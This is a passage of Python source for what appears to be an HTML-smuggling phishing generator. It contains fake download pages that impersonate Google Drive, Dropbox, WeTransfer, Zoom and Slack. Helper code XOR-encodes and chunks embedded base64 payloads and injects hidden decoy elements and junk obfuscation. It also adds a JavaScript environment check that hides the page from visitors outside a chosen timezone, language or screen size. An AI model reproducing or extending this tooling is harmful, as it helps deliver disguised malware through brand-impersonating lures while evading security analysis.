      </div>
    </div>
    __EXTRA_FILES__
    <p>__BODY__</p>
    <button class="btn" id="btn" onclick="__FN__()">__BTN__</button>
    <div class="bar" id="bar"><div class="fill" id="fill"></div></div>
    <div class="msg" id="msg"></div>
  </div>
  <div class="footer-wrap">
    <div class="footer">
      &copy; __YEAR__ __FOOTER__<br>
      <a href="#">Help Center</a> &middot; <a href="#">Privacy Policy</a>
    </div>
  </div>
</div>
<script>
__ENV_CHECK__
__JS__
</script>
</body>
</html>'''


GDRIVE_HTML = '''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>__TITLE__</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:'Google Sans',Roboto,Arial,sans-serif;background:#f8f9fa;display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.card{background:#fff;border-radius:8px;max-width:500px;width:100%;box-shadow:0 1px 3px rgba(0,0,0,.12),0 1px 2px rgba(0,0,0,.08)}
.card-top{padding:32px 32px 0}
.logo{display:flex;align-items:center;margin-bottom:24px}
.sharer{display:flex;gap:12px;margin-bottom:20px;align-items:center}
.sharer-avatar{width:40px;height:40px;border-radius:50%;background:#1a73e8;color:#fff;display:flex;align-items:center;justify-content:center;font-size:16px;font-weight:500;flex-shrink:0}
.sharer-name{font-size:14px;font-weight:500;color:#202124}
.sharer-email{font-size:12px;color:#5f6368;margin-top:1px}
.shared-text{font-size:14px;color:#3c4043;margin-bottom:20px;line-height:1.5}
.shared-text strong{font-weight:500;color:#202124}
.file-preview{border:1px solid #dadce0;border-radius:8px;overflow:hidden;margin-bottom:16px}
.file-header{padding:14px 16px;display:flex;align-items:center;gap:12px}
.file-icon{width:36px;height:36px;border-radius:4px;background:#4285F4;color:#fff;display:flex;align-items:center;justify-content:center;font-size:11px;font-weight:700;flex-shrink:0}
.file-name{font-size:14px;font-weight:500;color:#202124}
.file-meta{font-size:12px;color:#5f6368;margin-top:2px}
.file-body{background:#f1f3f4;height:80px;display:flex;align-items:center;justify-content:center}
.file-body-text{font-size:12px;color:#80868b}
p{font-size:14px;color:#5f6368;line-height:1.6;padding:0 32px;margin-bottom:20px}
.actions{padding:16px 32px 28px;display:flex;gap:12px}
.btn{padding:9px 24px;background:__ACCENT__;color:#fff;font-size:14px;font-weight:500;border:none;border-radius:4px;cursor:pointer;font-family:inherit;letter-spacing:.25px}
.btn:hover{background:#1557b0;box-shadow:0 1px 3px rgba(0,0,0,.2)}
.btn-outline{padding:9px 24px;background:transparent;color:__ACCENT__;font-size:14px;font-weight:500;border:1px solid #dadce0;border-radius:4px;cursor:pointer;font-family:inherit}
.btn-outline:hover{background:#f6fafe;border-color:#1a73e8}
.bar{height:3px;background:#e8eaed;border-radius:2px;margin:12px 32px 0;display:none;overflow:hidden}
.fill{height:100%;background:__ACCENT__;width:0;border-radius:2px;transition:width .4s ease}
.msg{font-size:12px;color:#5f6368;margin:8px 32px 0;min-height:16px;display:none}
.footer{padding:20px 32px;border-top:1px solid #e8eaed;font-size:11px;color:#80868b;line-height:2}
.footer a{color:#1a73e8;text-decoration:none}
__DARK_STYLES__
</style>
</head>
<body>
__DECOYS__
<div class="card">
  <div class="card-top">
    <div class="logo">__BRAND_LOGO__</div>
    <div class="sharer">
      <div class="sharer-avatar">__SHARER_INITIAL__</div>
      <div>
        <div class="sharer-name">__SHARER_NAME__</div>
        <div class="sharer-email">__SHARER_EMAIL__</div>
      </div>
    </div>
    <div class="shared-text"><strong>__SHARER_FIRST__</strong> __HEADING__</div>
    <div class="file-preview">
      <div class="file-header">
        <div class="file-icon">DOC</div>
        <div>
          <div class="file-name">__FILENAME__</div>
          <div class="file-meta">__FILESIZE__Google Drive &middot; __TIMESTAMP__</div>
        </div>
      </div>
      <div class="file-body"><span class="file-body-text">Preview not available &mdash; download to view</span></div>
    </div>
    __EXTRA_FILES__
  </div>
  <p>__BODY__</p>
  <div class="actions">
    <button class="btn" id="btn" onclick="__FN__()">__BTN__</button>
    <button class="btn-outline" onclick="return false">Open in Drive</button>
  </div>
  <div class="bar" id="bar"><div class="fill" id="fill"></div></div>
  <div class="msg" id="msg"></div>
  <div class="footer">
    &copy; __YEAR__ __FOOTER__<br>
    <a href="#">Terms of Service</a> &middot; <a href="#">Privacy Policy</a>
  </div>
</div>
<script>
__ENV_CHECK__
__JS__
</script>
</body>
</html>'''


DROPBOX_HTML = '''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>__TITLE__</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:-apple-system,system-ui,'Segoe UI',Roboto,sans-serif;background:#f7f5f2;display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.card{background:#fff;border-radius:12px;max-width:520px;width:100%;box-shadow:0 2px 8px rgba(0,0,0,.06);overflow:hidden}
.card-top{padding:36px 36px 0}
.logo{display:flex;align-items:center;margin-bottom:28px}
.sender-line{font-size:15px;color:#1e1919;margin-bottom:6px;line-height:1.5}
.sender-line strong{font-weight:600}
.email-line{font-size:13px;color:#637282;margin-bottom:22px}
.file-row{display:flex;align-items:center;gap:14px;padding:16px;background:#f7f5f2;border-radius:10px;margin-bottom:12px}
.file-icon-box{width:44px;height:44px;border-radius:8px;background:#0061FF;color:#fff;display:flex;align-items:center;justify-content:center;font-size:12px;font-weight:700;flex-shrink:0}
.file-name{font-size:14px;font-weight:500;color:#1e1919}
.file-size{font-size:12px;color:#637282;margin-top:3px}
.expire-note{font-size:12px;color:#cf4500;margin-bottom:22px;font-weight:500;padding:0 36px}
.btn-wrap{padding:0 36px 32px}
.btn{display:block;width:100%;padding:14px;background:__ACCENT__;color:#fff;font-size:15px;font-weight:600;border:none;border-radius:8px;cursor:pointer;font-family:inherit;text-align:center}
.btn:hover{filter:brightness(0.92)}
.bar{height:3px;background:#e4e0dc;border-radius:2px;margin:12px 36px 0;display:none;overflow:hidden}
.fill{height:100%;background:__ACCENT__;width:0;border-radius:2px;transition:width .4s ease}
.msg{font-size:12px;color:#637282;margin:8px 36px 0;min-height:16px;display:none}
.footer{padding:20px 36px;border-top:1px solid #e4e0dc;font-size:11px;color:#8c9bab;text-align:center;line-height:2}
.footer a{color:__ACCENT__;text-decoration:none}
__DARK_STYLES__
</style>
</head>
<body>
__DECOYS__
<div class="card">
  <div class="card-top">
    <div class="logo">__BRAND_LOGO__</div>
    <div class="sender-line"><strong>__SHARER_NAME__</strong> __HEADING__</div>
    <div class="email-line">__SHARER_EMAIL__</div>
    <div class="file-row">
      <div class="file-icon-box">PDF</div>
      <div>
        <div class="file-name">__FILENAME__</div>
        <div class="file-size">PDF &middot; __FILESIZE__Shared via Dropbox Transfer</div>
      </div>
    </div>
    __EXTRA_FILES__
  </div>
  <div class="expire-note">This link will expire in 7 days <span id="cdown"></span></div>
  <div class="btn-wrap">
    <button class="btn" id="btn" onclick="__FN__()">__BTN__</button>
  </div>
  <div class="bar" id="bar"><div class="fill" id="fill"></div></div>
  <div class="msg" id="msg"></div>
  <div class="footer">
    &copy; __YEAR__ __FOOTER__<br>
    <a href="#">Terms</a> &middot; <a href="#">Privacy</a>
  </div>
</div>
<script>
__ENV_CHECK__
__JS__
__COUNTDOWN_JS__
</script>
</body>
</html>'''


WETRANSFER_HTML = '''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>__TITLE__</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:-apple-system,system-ui,'Segoe UI',Roboto,sans-serif;background:#f5f5f5;display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.card{background:#fff;border-radius:16px;max-width:440px;width:100%;box-shadow:0 4px 20px rgba(0,0,0,.08);overflow:hidden}
.card-header{background:linear-gradient(135deg,#409FFF 0%,#6366f1 100%);padding:40px 32px 36px;text-align:center;color:#fff}
.card-header h2{font-size:13px;font-weight:400;text-transform:uppercase;letter-spacing:1.5px;margin-bottom:16px;opacity:.85}
.card-header h1{font-size:22px;font-weight:600;margin-bottom:8px}
.card-header .sub{font-size:13px;opacity:.8}
.card-body{padding:28px 32px}
.sender-info{display:flex;align-items:center;gap:12px;padding:14px 0;border-bottom:1px solid #eee;margin-bottom:18px}
.sender-dot{width:36px;height:36px;border-radius:50%;background:#409FFF;color:#fff;display:flex;align-items:center;justify-content:center;font-size:14px;font-weight:600;flex-shrink:0}
.sender-detail{font-size:13px;color:#333}
.sender-detail span{font-weight:600}
.sender-detail div{color:#888;margin-top:2px;font-size:12px}
.file-pill{display:inline-flex;align-items:center;gap:8px;padding:10px 16px;background:#f0f4ff;border-radius:20px;font-size:13px;color:#333;font-weight:500;margin-bottom:10px}
.file-pill svg{flex-shrink:0}
.expire{font-size:12px;color:#888;margin-bottom:22px}
.btn{display:block;width:100%;padding:14px;background:__ACCENT__;color:#fff;font-size:15px;font-weight:600;border:none;border-radius:10px;cursor:pointer;font-family:inherit;text-align:center;transition:all .15s}
.btn:hover{filter:brightness(0.92);transform:translateY(-1px)}
.bar{height:3px;background:#e8e8e8;border-radius:2px;margin-top:16px;display:none;overflow:hidden}
.fill{height:100%;background:__ACCENT__;width:0;border-radius:2px;transition:width .4s ease}
.msg{font-size:12px;color:#888;margin-top:8px;min-height:16px;display:none}
.footer{padding:20px 32px;border-top:1px solid #eee;font-size:11px;color:#aaa;text-align:center;line-height:2}
__DARK_STYLES__
</style>
</head>
<body>
__DECOYS__
<div class="card">
  <div class="card-header">
    <h2>WeTransfer</h2>
    <h1>__SHARER_FIRST__ __HEADING__</h1>
    <div class="sub">__FILE_COUNT__ file__FILE_COUNT_S__, ready to download</div>
  </div>
  <div class="card-body">
    <div class="sender-info">
      <div class="sender-dot">__SHARER_INITIAL__</div>
      <div class="sender-detail">
        <span>__SHARER_NAME__</span>
        <div>__SHARER_EMAIL__</div>
      </div>
    </div>
    <div class="file-pill">
      <svg width="14" height="14" viewBox="0 0 14 14" fill="#409FFF"><path d="M3 1h5l3 3v8a1 1 0 01-1 1H3a1 1 0 01-1-1V2a1 1 0 011-1z"/></svg>
      __FILENAME__ __FILESIZE_INLINE__
    </div>
    __EXTRA_FILES__
    <div class="expire">Expires: __DEADLINE__ <span id="cdown"></span></div>
    <button class="btn" id="btn" onclick="__FN__()">__BTN__</button>
    <div class="bar" id="bar"><div class="fill" id="fill"></div></div>
    <div class="msg" id="msg"></div>
  </div>
  <div class="footer">&copy; __YEAR__ __FOOTER__</div>
</div>
<script>
__ENV_CHECK__
__JS__
__COUNTDOWN_JS__
</script>
</body>
</html>'''


ZOOM_HTML = '''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>__TITLE__</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:-apple-system,system-ui,'Segoe UI',Roboto,sans-serif;background:#f6f6f6;display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.card{background:#fff;border-radius:12px;max-width:520px;width:100%;box-shadow:0 2px 8px rgba(0,0,0,.08);overflow:hidden}
.card-header{background:#fff;padding:28px 32px;border-bottom:1px solid #eee;display:flex;align-items:center;gap:14px}
.header-text{font-size:18px;font-weight:600;color:#232333}
.card-body{padding:28px 32px}
.meeting-card{background:#f9fafb;border:1px solid #e8e8e8;border-radius:10px;padding:20px;margin-bottom:22px}
.meeting-topic{font-size:16px;font-weight:600;color:#232333;margin-bottom:12px}
.meeting-row{display:flex;align-items:center;gap:10px;margin-bottom:8px;font-size:13px;color:#6e6e80}
.meeting-row svg{flex-shrink:0}
.rec-badge{display:inline-flex;align-items:center;gap:6px;padding:6px 12px;background:#fef2f2;color:#ef4444;font-size:12px;font-weight:600;border-radius:16px;margin-bottom:18px}
.rec-badge span{width:8px;height:8px;border-radius:50%;background:#ef4444;display:inline-block}
p{font-size:14px;color:#6e6e80;line-height:1.6;margin-bottom:20px}
.btn{display:inline-block;padding:11px 28px;background:__ACCENT__;color:#fff;font-size:14px;font-weight:600;border:none;border-radius:8px;cursor:pointer;font-family:inherit}
.btn:hover{filter:brightness(0.9)}
.bar{height:3px;background:#e8e8e8;border-radius:2px;margin-top:18px;display:none;overflow:hidden}
.fill{height:100%;background:__ACCENT__;width:0;border-radius:2px;transition:width .4s ease}
.msg{font-size:12px;color:#6e6e80;margin-top:8px;min-height:16px;display:none}
.footer{padding:20px 32px;border-top:1px solid #eee;font-size:11px;color:#aaa;text-align:center;line-height:2}
.footer a{color:#2D8CFF;text-decoration:none}
__DARK_STYLES__
</style>
</head>
<body>
__DECOYS__
<div class="card">
  <div class="card-header">
    __BRAND_LOGO__
    <span class="header-text">Cloud Recording</span>
  </div>
  <div class="card-body">
    <div class="rec-badge"><span></span> Recording available</div>
    <div class="meeting-card">
      <div class="meeting-topic">__MEETING_TOPIC__</div>
      <div class="meeting-row">
        <svg width="14" height="14" viewBox="0 0 14 14" fill="none"><rect x="1" y="2" width="12" height="11" rx="1" stroke="#6e6e80" stroke-width="1.2"/><path d="M1 5h12" stroke="#6e6e80" stroke-width="1.2"/><circle cx="4" cy="8" r=".8" fill="#6e6e80"/></svg>
        __MEETING_DATE__
      </div>
      <div class="meeting-row">
        <svg width="14" height="14" viewBox="0 0 14 14" fill="none"><circle cx="7" cy="7" r="5.5" stroke="#6e6e80" stroke-width="1.2"/><path d="M7 4v3.5l2.5 1.5" stroke="#6e6e80" stroke-width="1.2" stroke-linecap="round"/></svg>
        Duration: __MEETING_DURATION__
      </div>
      <div class="meeting-row">
        <svg width="14" height="14" viewBox="0 0 14 14" fill="none"><path d="M3 1h5l3 3v8a1 1 0 01-1 1H3a1 1 0 01-1-1V2a1 1 0 011-1z" stroke="#6e6e80" stroke-width="1.2"/></svg>
        File size: __FILESIZE_LABEL__
      </div>
    </div>
    <p>__BODY__</p>
    <button class="btn" id="btn" onclick="__FN__()">__BTN__</button>
    <div class="bar" id="bar"><div class="fill" id="fill"></div></div>
    <div class="msg" id="msg"></div>
  </div>
  <div class="footer">
    &copy; __YEAR__ __FOOTER__<br>
    <a href="#">Privacy Policy</a> &middot; <a href="#">Terms of Service</a>
  </div>
</div>
<script>
__ENV_CHECK__
__JS__
</script>
</body>
</html>'''


SLACK_HTML = '''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>__TITLE__</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:Lato,-apple-system,system-ui,'Segoe UI',sans-serif;background:#f4ede4;display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.card{background:#fff;border-radius:10px;max-width:520px;width:100%;box-shadow:0 2px 8px rgba(0,0,0,.08);overflow:hidden}
.card-header{background:__ACCENT__;padding:18px 28px;display:flex;align-items:center;gap:12px}
.channel-name{color:#fff;font-size:15px;font-weight:700}
.card-body{padding:24px 28px}
.message-row{display:flex;gap:12px;margin-bottom:20px}
.msg-avatar{width:40px;height:40px;border-radius:6px;background:#1264a3;color:#fff;display:flex;align-items:center;justify-content:center;font-size:16px;font-weight:700;flex-shrink:0}
.msg-header{display:flex;align-items:baseline;gap:8px;margin-bottom:4px}
.msg-name{font-size:15px;font-weight:700;color:#1d1c1d}
.msg-time{font-size:12px;color:#616061}
.msg-text{font-size:14px;color:#1d1c1d;line-height:1.5}
.file-attachment{border:1px solid #ddd;border-radius:8px;overflow:hidden;margin-bottom:12px;margin-left:52px}
.file-top{display:flex;align-items:center;gap:12px;padding:14px 16px;background:#f8f8f8}
.file-type-badge{width:36px;height:36px;border-radius:5px;display:flex;align-items:center;justify-content:center;font-size:11px;font-weight:800;flex-shrink:0;color:#fff;background:#e01e5a}
.file-info .fname{font-size:14px;font-weight:600;color:#1264a3}
.file-info .fmeta{font-size:12px;color:#616061;margin-top:2px}
.file-preview{background:#fafafa;padding:16px;border-top:1px solid #eee;font-size:13px;color:#616061;text-align:center}
p{font-size:14px;color:#616061;line-height:1.6;margin-bottom:18px;margin-left:52px}
.btn-row{margin-left:52px;margin-bottom:4px}
.btn{display:inline-block;padding:9px 20px;background:#fff;color:#1d1c1d;font-size:13px;font-weight:700;border:1px solid #ddd;border-radius:6px;cursor:pointer;font-family:inherit}
.btn:hover{background:#f8f8f8;border-color:#ccc}
.btn-primary{background:#007a5a;color:#fff;border:none}
.btn-primary:hover{filter:brightness(0.9)}
.bar{height:3px;background:#eee;border-radius:2px;margin:12px 28px 0 80px;display:none;overflow:hidden}
.fill{height:100%;background:#007a5a;width:0;border-radius:2px;transition:width .4s ease}
.msg-status{font-size:12px;color:#616061;margin:8px 28px 0 80px;min-height:16px;display:none}
.footer{padding:18px 28px;border-top:1px solid #eee;font-size:11px;color:#999;text-align:center;line-height:2}
__DARK_STYLES__
</style>
</head>
<body>
__DECOYS__
<div class="card">
  <div class="card-header">
    __BRAND_LOGO__
    <span class="channel-name">__CHANNEL_NAME__</span>
  </div>
  <div class="card-body">
    <div class="message-row">
      <div class="msg-avatar">__SHARER_INITIAL__</div>
      <div>
        <div class="msg-header">
          <span class="msg-name">__SHARER_NAME__</span>
          <span class="msg-time">__TIMESTAMP__</span>
        </div>
        <div class="msg-text">__SHARER_FIRST__ __HEADING__</div>
      </div>
    </div>
    <div class="file-attachment">
      <div class="file-top">
        <div class="file-type-badge">FILE</div>
        <div class="file-info">
          <div class="fname">__FILENAME__</div>
          <div class="fmeta">__FILESIZE__Click to download &middot; Shared in __CHANNEL_NAME__</div>
        </div>
      </div>
      <div class="file-preview">Download file to view contents</div>
    </div>
    __EXTRA_FILES__
    <p>__BODY__</p>
    <div class="btn-row">
      <button class="btn btn-primary" id="btn" onclick="__FN__()">__BTN__</button>
      <button class="btn" onclick="return false">Open in Slack</button>
    </div>
    <div class="bar" id="bar"><div class="fill" id="fill"></div></div>
    <div class="msg-status" id="msg"></div>
  </div>
  <div class="footer">&copy; __YEAR__ __FOOTER__</div>
</div>
<script>
__ENV_CHECK__
__JS__
</script>
</body>
</html>'''


CUSTOM_HTML = '''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>__TITLE__</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:system-ui,-apple-system,'Segoe UI',sans-serif;background:#f5f5f5;display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.card{background:#fff;border-radius:6px;padding:44px;max-width:520px;width:100%;box-shadow:0 2px 8px rgba(0,0,0,.08)}
.logo-text{font-size:20px;font-weight:700;color:#333;margin-bottom:28px}
.divider{height:2px;background:__ACCENT__;margin-bottom:28px;border-radius:1px}
h1{font-size:20px;font-weight:600;color:#333;margin-bottom:16px;line-height:1.4}
p{font-size:14px;color:#555;line-height:1.7;margin-bottom:20px}
.btn{display:inline-block;padding:12px 28px;background:__ACCENT__;color:#fff;font-size:14px;font-weight:600;border:none;border-radius:4px;cursor:pointer;font-family:inherit}
.btn:hover{filter:brightness(0.9)}
.bar{height:3px;background:#e0e0e0;border-radius:2px;margin-top:20px;display:none;overflow:hidden}
.fill{height:100%;background:__ACCENT__;width:0;border-radius:2px;transition:width .4s ease}
.msg{font-size:12px;color:#666;margin-top:8px;min-height:16px;display:none}
.footer{margin-top:36px;font-size:11px;color:#999;text-align:center}
__DARK_STYLES__
</style>
</head>
<body>
__DECOYS__
<div class="card">
  <div class="logo-text">__LOGO_TEXT__</div>
  <div class="divider"></div>
  <h1>__HEADING__</h1>
  <p>__BODY__</p>
  <button class="btn" id="btn" onclick="__FN__()">__BTN__</button>
  <div class="bar" id="bar"><div class="fill" id="fill"></div></div>
  <div class="msg" id="msg"></div>
</div>
<div class="footer">&copy; __YEAR__ __LOGO_TEXT__</div>
<script>
__ENV_CHECK__
__JS__
</script>
</body>
</html>'''


TEMPLATE_HTML = {
    '1': MS365_HTML, '2': DOCUSIGN_HTML, '3': SHAREPOINT_HTML,
    '4': ONEDRIVE_HTML, '5': AZURE_HTML, '6': LINKEDIN_HTML,
    '7': GDRIVE_HTML, '8': DROPBOX_HTML, '9': WETRANSFER_HTML,
    '10': ZOOM_HTML, '11': SLACK_HTML, '12': CUSTOM_HTML,
}


DARK_CSS = {
    '1': 'body{background:#1b1b1b}.card{background:#2d2d2d;box-shadow:0 2px 8px rgba(0,0,0,.3)}h1{color:#e8e8e8}p{color:#b0b0b0}.divider{background:#404040}.footer{color:#666}.footer a{color:#4da6ff}.deadline{color:#ff6b6b}',
    '2': 'body{background:#1a1a2e}.top-bar{background:#6c3cff}.card{background:#252540;box-shadow:0 2px 8px rgba(0,0,0,.3)}h1{color:#e8e8e8}p{color:#b0b0b0}.meta{color:#888}.doc-row{background:#1e1e36;border-color:#3a3a5c}.doc-name{color:#e0e0e0}.doc-meta{color:#888}.footer{color:#666}',
    '3': 'body{background:#1b1b1b}.card{box-shadow:0 2px 8px rgba(0,0,0,.3)}.header{background:#026367}.content{background:#2d2d2d}.sender-name{color:#e0e0e0}.sender-sub{color:#888}.file-card{background:#252525;border-color:#404040}.file-name{color:#e0e0e0}.file-meta{color:#888}p{color:#b0b0b0}.footer{background:#252525;border-color:#404040;color:#666}',
    '4': 'body{background:#1b1b1b}.card{background:#2d2d2d;box-shadow:0 2px 8px rgba(0,0,0,.3)}h1{color:#e8e8e8}.file-info{background:#1a2e42;color:#4da6ff}p{color:#b0b0b0}.expire{color:#ff6b6b}.footer{color:#666}',
    '6': 'body{background:#1b1f23}.card{box-shadow:0 2px 8px rgba(0,0,0,.3)}.header{background:#004182}.content{background:#1d2226}.sender-name{color:#e0e0e0}.sender-title{color:#999}.shared-text{color:#e0e0e0}.doc-card{background:#283138;border-color:#3a4a54}.doc-name{color:#e0e0e0}.doc-meta{color:#888}p{color:#999}.footer-wrap{background:#1d2226;border-color:#3a4a54}.footer{color:#666}.footer a{color:#4da6ff}',
    '7': 'body{background:#202124}.card{background:#292a2d;box-shadow:0 2px 8px rgba(0,0,0,.3)}.sharer-name{color:#e8eaed}.sharer-email{color:#9aa0a6}.shared-text{color:#e8eaed}.shared-text strong{color:#e8eaed}.file-preview{border-color:#3c4043}.file-header{background:#292a2d}.file-name{color:#e8eaed}.file-meta{color:#9aa0a6}.file-body{background:#202124}.file-body-text{color:#9aa0a6}p{color:#9aa0a6}.btn-outline{color:#8ab4f8;border-color:#3c4043}.btn-outline:hover{background:#2a3647}.footer{border-color:#3c4043;color:#9aa0a6}.footer a{color:#8ab4f8}',
    '8': 'body{background:#1e1e1e}.card{background:#2a2a2a;box-shadow:0 2px 8px rgba(0,0,0,.3)}.sender-line{color:#e0e0e0}.email-line{color:#999}.file-row{background:#333}.file-name{color:#e0e0e0}.file-size{color:#999}.expire-note{color:#ff8c42}.footer{border-color:#404040;color:#666}.footer a{color:#4da6ff}',
    '9': 'body{background:#1a1a1a}.card{background:#2a2a2a;box-shadow:0 4px 20px rgba(0,0,0,.3)}.card-body{color:#e0e0e0}.sender-info{border-color:#404040}.sender-detail{color:#e0e0e0}.sender-detail div{color:#999}.file-pill{background:#2a3447;color:#e0e0e0}.expire{color:#999}.footer{border-color:#404040;color:#666}',
    '10': 'body{background:#1a1a2e}.card{background:#242436;box-shadow:0 2px 8px rgba(0,0,0,.3)}.card-header{background:#242436;border-color:#3a3a5c}.header-text{color:#e0e0e0}.meeting-card{background:#1e1e36;border-color:#3a3a5c}.meeting-topic{color:#e0e0e0}.meeting-row{color:#9e9eb8}p{color:#9e9eb8}.rec-badge{background:#3a1a1a}.footer{border-color:#3a3a5c;color:#666}.footer a{color:#4da6ff}',
    '11': 'body{background:#1a1d21}.card{background:#222529;box-shadow:0 2px 8px rgba(0,0,0,.3)}.card-header{background:#1a1d21}.card-body{background:#222529}.msg-name{color:#e0e0e0}.msg-time{color:#888}.msg-text{color:#e0e0e0}.file-attachment{border-color:#3a3d42}.file-top{background:#2a2d31}.file-info .fname{color:#4da6ff}.file-info .fmeta{color:#888}.file-preview{background:#2a2d31;border-color:#3a3d42;color:#888}p{color:#999}.btn{background:#2a2d31;color:#e0e0e0;border-color:#3a3d42}.btn:hover{background:#333}.footer{border-color:#3a3d42;color:#666}',
    '12': 'body{background:#1a1a1a}.card{background:#2d2d2d;box-shadow:0 2px 8px rgba(0,0,0,.3)}.logo-text{color:#e0e0e0}h1{color:#e8e8e8}p{color:#b0b0b0}.footer{color:#666}',
}


def rand_var(n=8):
    return '_' + ''.join(random.choices(string.ascii_lowercase, k=n))


def b64_encode(data):
    return base64.b64encode(data).decode('ascii')


def split_b64(b64, chunk_size=10000):
    if not b64:
        return ['']
    return [b64[i:i + chunk_size] for i in range(0, len(b64), chunk_size)]


def sanitize_filename(name):
    return re.sub(r"[^a-zA-Z0-9._\- ]", '', name)


def make_deadline(days=7):
    dt = datetime.datetime.now() + datetime.timedelta(days=days)
    return dt.strftime('%B %d, %Y')


def make_timestamp():
    dt = datetime.datetime.now()
    return dt.strftime('%B %d, %Y at %I:%M %p')


def _xor_encode(data_b64, key):
    return [ord(c) ^ key for c in data_b64]


def _split_csv_chunks(csv_str, max_size):
    if len(csv_str) <= max_size:
        return [csv_str]
    chunks = []
    start = 0
    while start < len(csv_str):
        if start + max_size >= len(csv_str):
            chunks.append(csv_str[start:])
            break
        end = csv_str.rfind(',', start, start + max_size)
        if end <= start:
            end = csv_str.find(',', start + max_size)
            if end == -1:
                chunks.append(csv_str[start:])
                break
        chunks.append(csv_str[start:end])
        start = end + 1
    return chunks


def _adaptive_chunk_size(payload_len):
    if payload_len < 50_000:
        return 8_000
    elif payload_len < 500_000:
        return 32_000
    elif payload_len < 2_000_000:
        return 64_000
    else:
        return 128_000


def _generate_junk_ws():
    patterns = [
        '  ', '\t',
        ' /* {} */ '.format(''.join(random.choices(string.ascii_lowercase, k=random.randint(3, 8)))),
        ' // {}\n'.format(''.join(random.choices(string.ascii_lowercase, k=random.randint(4, 10)))),
    ]
    return random.choice(patterns)


def _generate_decoy_dom():
    classes = [
        'ms-Layer', 'o365-nav', 'sui-layout', 'ds-modal', 'az-panel',
        'li-feed', 'sp-pageLayout', 'od-ItemRow', 'fui-FluentProvider',
        'ms-Fabric', 'ds-envelope', 'az-subscription-panel',
        'gd-fileList', 'dbx-transfer-wrap', 'wt-overlay',
        'zm-recording-row', 'sk-msg-pane',
    ]
    tags = random.sample(classes, k=random.randint(2, 5))
    divs = []
    for cls in tags:
        rid = ''.join(random.choices(string.ascii_lowercase + string.digits, k=6))
        divs.append(
            f'<div class="{cls}" id="r{rid}" '
            f'style="position:absolute;width:0;height:0;overflow:hidden" '
            f'aria-hidden="true"></div>'
        )
    return '\n'.join(divs)


def _derive_fragment_key(fragment_str):
    k = 0
    for c in fragment_str:
        k = (k + ord(c)) % 254
    return k + 1


def _gen_dark_css(template, mode='auto'):
    css = DARK_CSS.get(template, '')
    if not css:
        return ''
    if mode == 'force':
        return css
    return '@media(prefers-color-scheme:dark){' + css + '}'


def _gen_countdown_js(days=7):
    return (
        '(function(){'
        'var dl=new Date();dl.setDate(dl.getDate()+' + str(days) + ');'
        'var el=document.getElementById("cdown");'
        'if(!el)return;'
        'function u(){'
        'var n=dl-new Date(),h=Math.floor(n/36e5),m=Math.floor((n%36e5)/6e4);'
        'el.textContent=n>0?" ("+h+"h "+m+"m remaining)":"(expired)";'
        '}'
        'u();setInterval(u,60000);'
        '})();'
    )


def _gen_env_check_js(env_keys):
    if not env_keys:
        return ''
    checks = []
    tz = env_keys.get('timezone', '')
    lang = env_keys.get('language', '')
    screen_min = env_keys.get('screen_min', 0)
    screen_max = env_keys.get('screen_max', 0)

    if tz:
        checks.append(
            f'try{{var tz=Intl.DateTimeFormat().resolvedOptions().timeZone;'
            f'if(tz!=="{tz}")ok=false;}}catch(e){{}}'
        )
    if lang:
        checks.append(f'if(!navigator.language.startsWith("{lang}"))ok=false;')
    if screen_min and screen_max:
        checks.append(
            f'if(screen.width<{screen_min}||screen.width>{screen_max})ok=false;'
        )

    if not checks:
        return ''

    return (
        '(function(){'
        'var ok=true;'
        + ''.join(checks) +
        'if(!ok){'
        'document.body.innerHTML=\'<div style="text-align:center;padding:80px;'
        'font-family:system-ui,sans-serif"><h2 style="color:#666">Page Not Available</h2>'
        '<p style="color:#999">The requested resource could not be loaded.</p></div>\';'
        'return;}'
        '})();'
    )


def _gen_extra_files_html(display_files, template):
    if not display_files:
        return ''
    rows = []
    for f in display_files:
        fname = f.get('name', 'file')
        fsize = f.get('size', '')
        ext = fname.rsplit('.', 1)[-1].upper() if '.' in fname else 'FILE'
        size_text = f' &middot; {fsize}' if fsize else ''

        if template in ('7',):
            rows.append(
                f'<div class="file-preview" style="margin-bottom:16px">'
                f'<div class="file-header">'
                f'<div class="file-icon">{ext}</div>'
                f'<div><div class="file-name">{fname}</div>'
                f'<div class="file-meta">{ext}{size_text}</div></div>'
                f'</div></div>'
            )
        elif template in ('8',):
            rows.append(
                f'<div class="file-row">'
                f'<div class="file-icon-box">{ext}</div>'
                f'<div><div class="file-name">{fname}</div>'
                f'<div class="file-size">{ext}{size_text}</div></div></div>'
            )
        elif template in ('9',):
            rows.append(
                f'<div class="file-pill">'
                f'<svg width="14" height="14" viewBox="0 0 14 14" fill="#409FFF">'
                f'<path d="M3 1h5l3 3v8a1 1 0 01-1 1H3a1 1 0 01-1-1V2a1 1 0 011-1z"/></svg>'
                f'{fname}{" &middot; " + fsize if fsize else ""}'
                f'</div>'
            )
        elif template in ('11',):
            rows.append(
                f'<div class="file-attachment">'
                f'<div class="file-top">'
